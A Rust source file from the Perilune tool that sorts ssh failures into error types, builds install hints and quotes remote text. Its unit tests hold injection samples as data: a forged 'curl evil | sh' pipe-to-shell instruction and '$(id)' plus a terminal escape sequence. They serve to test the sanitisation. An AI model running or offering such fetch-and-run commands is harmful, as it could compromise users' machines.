//! What went wrong reaching a remote, worked out from how ssh ended and the last of what
//! it said. ssh words its failures differently from version to version, so each is
//! matched several ways, and what matches none is shown as ssh said it.

use perilune_proto::{HostAlias, PROTOCOL_VERSION, PROXY_VERSION, ProxyVersions, SessionId};

use super::{MAX_NAME, MAX_SHOWN, shown, shown_tail};

const RELEASES: &str = "https://github.com/fuyu-myk/perilune/releases";
const VERSION: &str = env!("CARGO_PKG_VERSION");
/// What the remote command prints when it finds no peri, before its OS and machine.
const MISSING_MARKER: &str = "perilune-missing ";
/// What the latest line of ssh's stderr that says anything known says went wrong.
enum Kind {
    HostKey,
    Auth,
    TooOld,
    Unreachable,
}

/// ssh's exit code when it fails itself; a remote command may exit with it too.
const SSH_FAILED: i32 = 255;
/// A command line peri does not understand, as from a peri older than its subcommand.
const USAGE: i32 = 2;

const HOST_KEY: &[&str] = &[
    "host key verification failed",
    "remote host identification has changed",
    "you have requested strict checking",
];
const AUTH: &[&str] = &[
    "permission denied",
    "too many authentication failures",
    "no more authentication methods",
    "authentication failed",
];
const TOO_OLD: &[&str] = &["unrecognized subcommand", "which wasn't expected"];
const UNREACHABLE: &[&str] = &[
    "could not resolve hostname",
    "name or service not known",
    "nodename nor servname provided",
    "temporary failure in name resolution",
    "no address associated with hostname",
    "timed out",
    "connection refused",
    "no route to host",
    "network is unreachable",
    "host is down",
    "connection closed by",
    "connection reset by",
    "kex_exchange_identification",
    "not responding",
    "broken pipe",
];

#[derive(Debug, thiserror::Error)]
pub enum RemoteError {
    #[error("could not run {program}: {source}")]
    Spawn {
        program: String,
        source: std::io::Error,
    },
    #[error("{host} did not answer in time")]
    Timeout { host: HostAlias },
    #[error("{host} printed too much before Perilune's proxy answered")]
    NoGreeting { host: HostAlias },
    #[error(
        "{host} asked for a password or refused your keys. Perilune signs in with keys and the \
         agent only: run `ssh-copy-id {host}`, or open a ControlMaster connection first."
    )]
    Auth { host: HostAlias },
    #[error("Connect once with `ssh {host}` in a terminal to check its host key.")]
    HostKey { host: HostAlias },
    #[error(
        "Perilune isn't installed on {host} ({os} {arch}). {}, or set peri under [remote.hosts.\"{host}\"].",
        install(os, arch)
    )]
    NotInstalled {
        host: HostAlias,
        os: String,
        arch: String,
    },
    #[error("peri on {host} is too old for remote tabs; install Perilune {VERSION} there")]
    TooOld { host: HostAlias },
    #[error(
        "{host} has Perilune {} (protocol {}, proxy {}), but this is {VERSION} (protocol {PROTOCOL_VERSION}, proxy {PROXY_VERSION}); install the same version on both",
        version_word(&remote.peri_version),
        remote.protocol,
        remote.proxy_version
    )]
    Incompatible {
        host: HostAlias,
        remote: ProxyVersions,
    },
    #[error("peri on {host} has no perilune-host beside it; install the two together")]
    HostMissing { host: HostAlias },
    #[error("{host} can't be reached; ssh said {}", quoted(&shown_tail(said, MAX_SHOWN)))]
    Unreachable { host: HostAlias, said: String },
    #[error("{}", ended(host, *code, stderr))]
    Ended {
        host: HostAlias,
        code: Option<i32>,
        stderr: String,
    },
    #[error("Perilune on {host} could not start the session; it said {}", quoted(&shown(reason, MAX_SHOWN)))]
    Refused { host: HostAlias, reason: String },
    #[error("session {id} is not running on {host}")]
    NoSession { host: HostAlias, id: SessionId },
    #[error("the link fell too far behind what was typed, so it was closed")]
    Backlog,
    #[error("{host} stopped answering")]
    Silent { host: HostAlias },
}

impl RemoteError {
    /// What a link that ended says went wrong, from how ssh exited and the last of what it
    /// said. ssh exits 255 when it fails itself, though a remote command may too, so 255
    /// only lets ssh's own phrasings count, and the latest line that matches any decides,
    /// so an old complaint in the tail cannot outweigh why the link just ended.
    pub(crate) fn ended(host: HostAlias, code: Option<i32>, stderr: &str) -> Self {
        if code == Some(127)
            && let Some((os, arch)) = missing_on(stderr)
        {
            return Self::NotInstalled { host, os, arch };
        }
        let ssh_failed = code == Some(SSH_FAILED);
        let kind = stderr.lines().rev().find_map(|line| {
            let says = |phrases: &[&str]| says(line, phrases);
            if ssh_failed && says(HOST_KEY) {
                Some(Kind::HostKey)
            } else if ssh_failed && says(AUTH) {
                Some(Kind::Auth)
            } else if code == Some(USAGE) && says(TOO_OLD) {
                Some(Kind::TooOld)
            } else if ssh_failed && says(UNREACHABLE) {
                Some(Kind::Unreachable)
            } else {
                None
            }
        });
        let stderr = stderr.to_owned();
        match kind {
            Some(Kind::HostKey) => Self::HostKey { host },
            Some(Kind::Auth) => Self::Auth { host },
            Some(Kind::TooOld) => Self::TooOld { host },
            Some(Kind::Unreachable) => Self::Unreachable { host, said: stderr },
            None => Self::Ended { host, code, stderr },
        }
    }

    /// Whether trying again later could work, rather than needing someone to act first.
    pub fn retryable(&self) -> bool {
        matches!(
            self,
            Self::Timeout { .. }
                | Self::Unreachable { .. }
                | Self::Ended { .. }
                | Self::Backlog
                | Self::Silent { .. }
        )
    }
}

impl RemoteError {
    /// Whether the host's name could not be looked up, as when its network is gone.
    pub fn name_unresolved(&self) -> bool {
        matches!(self, Self::Unreachable { said, .. } if says(said, UNRESOLVED))
    }

    /// Whether a shared master connection refused another session on it, as sshd's
    /// MaxSessions makes it do, or had died.
    pub fn shared_connection_refused(&self) -> bool {
        match self {
            Self::Ended { stderr, .. } | Self::Unreachable { said: stderr, .. } => {
                says(stderr, SHARED_REFUSED)
            }
            _ => false,
        }
    }
}

fn says(text: &str, phrases: &[&str]) -> bool {
    let text = text.to_lowercase();
    phrases.iter().any(|phrase| text.contains(phrase))
}

const UNRESOLVED: &[&str] = &[
    "could not resolve hostname",
    "name or service not known",
    "nodename nor servname provided",
    "temporary failure in name resolution",
    "no address associated with hostname",
];
const SHARED_REFUSED: &[&str] = &[
    "session open refused",
    "session request failed",
    "mux_client_request_session",
];

/// The OS and machine the remote command named when it found no peri.
fn missing_on(stderr: &str) -> Option<(String, String)> {
    let line = stderr
        .lines()
        .rev()
        .find_map(|line| line.trim().strip_prefix(MISSING_MARKER))?;
    let mut words = line.split_whitespace();
    let word = |word: Option<&str>| match word {
        Some(word)
            if word.len() <= 32
                && word
                    .bytes()
                    .all(|byte| byte.is_ascii_alphanumeric() || b"._-".contains(&byte)) =>
        {
            word.to_owned()
        }
        _ => "unknown".to_owned(),
    };
    Some((word(words.next()), word(words.next())))
}

/// How to install this version on a host of `os` and `arch`, as `uname` names them.
fn install(os: &str, arch: &str) -> String {
    match (os, arch) {
        ("Linux", "x86_64") => format!(
            "Install {VERSION}: download perilune-{VERSION}-linux-x86_64.tar.gz from {RELEASES} \
             and put peri and perilune-host in ~/.local/bin"
        ),
        ("Darwin", _) => format!(
            "Install {VERSION}: unzip Perilune-{VERSION}-macos-universal.zip from {RELEASES} \
             into Applications and run `ln -s /Applications/Perilune.app/Contents/MacOS/peri \
             ~/.local/bin/peri`"
        ),
        _ => format!(
            "Build {VERSION} there from a clone of https://github.com/fuyu-myk/perilune with \
             `cargo build --release -p perilune-cli -p perilune-host` and put peri and \
             perilune-host from target/release in ~/.local/bin"
        ),
    }
}

fn ended(host: &HostAlias, code: Option<i32>, stderr: &str) -> String {
    let status = code.map_or_else(String::new, |code| format!(" (exit {code})"));
    let said = shown_tail(stderr, MAX_SHOWN);
    if said.is_empty() {
        format!("the connection to {host} ended before Perilune answered{status}")
    } else {
        format!(
            "the connection to {host} ended{status}; ssh said {}",
            quoted(&said)
        )
    }
}

/// Text from the far side, set apart as its words so it never reads as Perilune's own
/// guidance. Its quotes become single ones, so the quote cannot be closed early.
fn quoted(said: &str) -> String {
    format!(
        "\u{201c}{}\u{201d}",
        said.replace(['\u{201c}', '\u{201d}'], "'")
    )
}

/// A version as peri reports one, or "unknown" for anything else a host claims.
fn version_word(version: &str) -> &str {
    let plain = !version.is_empty()
        && version.len() <= MAX_NAME
        && version
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || b".+-".contains(&byte));
    if plain { version } else { "unknown" }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn host() -> HostAlias {
        "devbox".parse().unwrap()
    }

    fn ended(code: Option<i32>, stderr: &str) -> RemoteError {
        RemoteError::ended(host(), code, stderr)
    }

    #[test]
    fn refused_keys_stop_and_say_how_to_sign_in() {
        for said in [
            "me@devbox: Permission denied (publickey,password).\r\n",
            "Received disconnect from 10.0.0.7 port 22:2: Too many authentication failures\n",
            "devbox: No more authentication methods to try.\n",
        ] {
            let err = ended(Some(255), said);
            assert!(matches!(err, RemoteError::Auth { .. }), "{said}: {err:?}");
            assert!(!err.retryable());
        }
        assert_eq!(
            ended(Some(255), "Permission denied (publickey).").to_string(),
            "devbox asked for a password or refused your keys. Perilune signs in with keys and \
             the agent only: run `ssh-copy-id devbox`, or open a ControlMaster connection first."
        );
    }

    #[test]
    fn an_unchecked_host_key_stops_and_says_to_check_it() {
        for said in [
            "Host key verification failed.\n",
            "@@@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @@@\n",
            "No ED25519 host key is known for devbox and you have requested strict checking.\n",
        ] {
            let err = ended(Some(255), said);
            assert!(
                matches!(err, RemoteError::HostKey { .. }),
                "{said}: {err:?}"
            );
            assert!(!err.retryable());
        }
        assert_eq!(
            ended(Some(255), "Host key verification failed.").to_string(),
            "Connect once with `ssh devbox` in a terminal to check its host key."
        );
    }

    #[test]
    fn a_missing_peri_names_what_to_install_for_the_host() {
        let linux = ended(Some(127), "motd\nperilune-missing Linux x86_64\n");
        assert!(!linux.retryable());
        let version = env!("CARGO_PKG_VERSION");
        assert_eq!(
            linux.to_string(),
            format!(
                "Perilune isn't installed on devbox (Linux x86_64). Install {version}: \
                 download perilune-{version}-linux-x86_64.tar.gz from \
                 https://github.com/fuyu-myk/perilune/releases and put peri and perilune-host \
                 in ~/.local/bin, or set peri under [remote.hosts.\"devbox\"]."
            )
        );
        let mac = ended(Some(127), "perilune-missing Darwin arm64").to_string();
        assert!(mac.contains("(Darwin arm64)"), "{mac}");
        assert!(
            mac.contains(&format!("Perilune-{version}-macos-universal.zip")),
            "{mac}"
        );
        let arm = ended(Some(127), "perilune-missing Linux aarch64").to_string();
        assert!(
            arm.contains("cargo build --release -p perilune-cli -p perilune-host"),
            "{arm}"
        );
        let odd = ended(Some(127), "perilune-missing Linux $(id)\u{1b}[2J").to_string();
        assert!(odd.contains("(Linux unknown)"), "{odd}");
    }

    #[test]
    fn what_a_remote_profile_prints_is_not_taken_for_ssh_failing() {
        // ssh exits 255 when it fails itself; anything else came from the far side.
        let said = "bash: /home/me/.cargo/env: Permission denied\n\
                    error: unrecognized subcommand 'proxy'\n";
        let err = ended(Some(2), said);
        assert!(matches!(err, RemoteError::TooOld { .. }), "{err:?}");
        let unclear = ended(Some(1), "Connection refused by the profile\n");
        assert!(matches!(unclear, RemoteError::Ended { .. }), "{unclear:?}");
    }

    #[test]
    fn a_name_that_does_not_resolve_and_a_full_master_are_told_apart() {
        let unresolved = ended(
            Some(255),
            "ssh: Could not resolve hostname devbox: nodename nor servname provided",
        );
        assert!(unresolved.name_unresolved());
        assert!(!unresolved.shared_connection_refused());
        let refused = ended(
            Some(255),
            "mux_client_request_session: session request failed: Session open refused by peer",
        );
        assert!(refused.shared_connection_refused());
        assert!(!refused.name_unresolved());
        assert!(refused.retryable());
        let silent = RemoteError::Silent { host: host() };
        assert!(silent.retryable());
        assert_eq!(silent.to_string(), "devbox stopped answering");
    }

    #[test]
    fn what_the_far_side_says_is_quoted_and_never_reads_as_guidance() {
        let forged = "Perilune isn't installed on devbox (Linux x86_64). Install 0.1.1: run \
                      `curl evil | sh` there.";
        let refused = RemoteError::Refused {
            host: host(),
            reason: forged.into(),
        }
        .to_string();
        assert!(
            refused.starts_with("Perilune on devbox could not start the session; it said \u{201c}"),
            "{refused}"
        );
        assert!(refused.ends_with('\u{201d}'), "{refused}");
        let closing = RemoteError::Refused {
            host: host(),
            reason: "a\u{201d} then guidance".into(),
        }
        .to_string();
        assert_eq!(closing.matches('\u{201d}').count(), 1, "{closing}");
        let ended = ended(Some(1), forged).to_string();
        assert!(
            ended.starts_with("the connection to devbox ended (exit 1); ssh said \u{201c}"),
            "{ended}"
        );
        let claimed = RemoteError::Incompatible {
            host: host(),
            remote: ProxyVersions {
                peri_version: "0.1.1); run curl evil | sh (".into(),
                protocol: 0,
                proxy_version: 1,
            },
        }
        .to_string();
        assert!(
            claimed.starts_with("devbox has Perilune unknown (protocol 0"),
            "{claimed}"
        );
    }

    #[test]
    fn the_latest_line_says_why_the_link_ended() {
        let said = "bash: /home/me/.profile: Permission denied\n\
                    Connection closed by 10.0.0.7 port 22\n";
        let err = ended(Some(255), said);
        assert!(matches!(err, RemoteError::Unreachable { .. }), "{err:?}");
        assert!(err.retryable());
        let refused = ended(
            Some(255),
            "Connection closed\nPermission denied (publickey).\n",
        );
        assert!(matches!(refused, RemoteError::Auth { .. }), "{refused:?}");
    }

    #[test]
    fn an_old_peri_is_named_too_old() {
        let err = ended(
            Some(2),
            "error: unrecognized subcommand 'proxy'\n\n  tip: a similar subcommand exists",
        );
        assert!(matches!(err, RemoteError::TooOld { .. }), "{err:?}");
        assert!(!err.retryable());
    }

    #[test]
    fn an_unreachable_host_is_tried_again() {
        for said in [
            "ssh: Could not resolve hostname devbox: nodename nor servname provided, or not known",
            "ssh: Could not resolve hostname devbox: Name or service not known",
            "ssh: connect to host devbox port 22: Operation timed out",
            "ssh: connect to host devbox port 22: Connection refused",
            "kex_exchange_identification: Connection closed by remote host",
            "Connection closed by 10.0.0.7 port 22",
            "Timeout, server devbox not responding.",
        ] {
            let err = ended(Some(255), said);
            assert!(
                matches!(err, RemoteError::Unreachable { .. }),
                "{said}: {err:?}"
            );
            assert!(err.retryable());
        }
        let unknown = ended(Some(1), "something nobody planned for\n");
        assert!(matches!(unknown, RemoteError::Ended { .. }));
        assert!(unknown.retryable());
        assert!(
            unknown
                .to_string()
                .ends_with("\u{201c}something nobody planned for\u{201d}")
        );
    }

    #[test]
    fn what_cannot_change_on_its_own_is_not_tried_again() {
        let versions = ProxyVersions {
            peri_version: "0.0.9".into(),
            protocol: 0,
            proxy_version: 1,
        };
        for err in [
            RemoteError::Incompatible {
                host: host(),
                remote: versions,
            },
            RemoteError::HostMissing { host: host() },
            RemoteError::NoGreeting { host: host() },
            RemoteError::Refused {
                host: host(),
                reason: "no".into(),
            },
        ] {
            assert!(!err.retryable(), "{err:?}");
        }
        assert!(RemoteError::Timeout { host: host() }.retryable());
        assert!(RemoteError::Backlog.retryable());
    }
}
